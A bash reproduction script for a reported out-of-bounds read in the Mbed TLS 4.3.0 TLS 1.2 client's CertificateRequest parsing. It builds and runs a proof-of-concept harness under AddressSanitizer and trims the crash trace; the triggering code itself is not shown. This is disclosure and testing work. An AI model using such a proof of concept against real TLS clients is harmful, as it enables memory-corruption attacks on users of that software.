#!/bin/bash
# Mbed TLS 4.3.0: out-of-bounds read in the TLS 1.2 client when it parses the
# certificate_authorities list of a CertificateRequest message
#   MBEDTLS_SRC=/path/to/mbedtls-4.3.0 ./repro.sh
#   WORK=<dir>   optional build directory (default /tmp/mb-poc)
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
: "${MBEDTLS_SRC:?set MBEDTLS_SRC to the Mbed TLS 4.3.0 source tree}"
WORK=${WORK:-/tmp/mb-poc}
"$HERE/build.sh" "$MBEDTLS_SRC" "$WORK" > /dev/null || { echo "build failed, see $WORK/build.log"; exit 1; }
ASAN_OPTIONS=detect_leaks=0 "$WORK/mb_careq_poc" "$HERE/certs/srv.der" "$HERE/certs/srv.key.der" 2>&1 \
    | grep -E '^input buffer|^CertificateRequest|^handshake step|^mbedtls_ssl_handshake_step|ERROR: AddressSanitizer|^READ of size|is located|^    #[0-9]+ 0x[0-9a-f]+ in ' \
    | sed "s/^==[0-9]*==//; s#$WORK/build/##; s#$MBEDTLS_SRC/##; s/ on address .*//; s#0x[0-9a-f]* in ##; s#0x[0-9a-f]*##g; s/ region \[.*/ region/; s/ allocated by thread T0 here://; s/ at  *thread T0//" \
    | awk '/^    #[5-9] /{next} /__libc_start|in calloc|in mbedtls_ssl_setup/{next} {print} /is located/{exit}' 
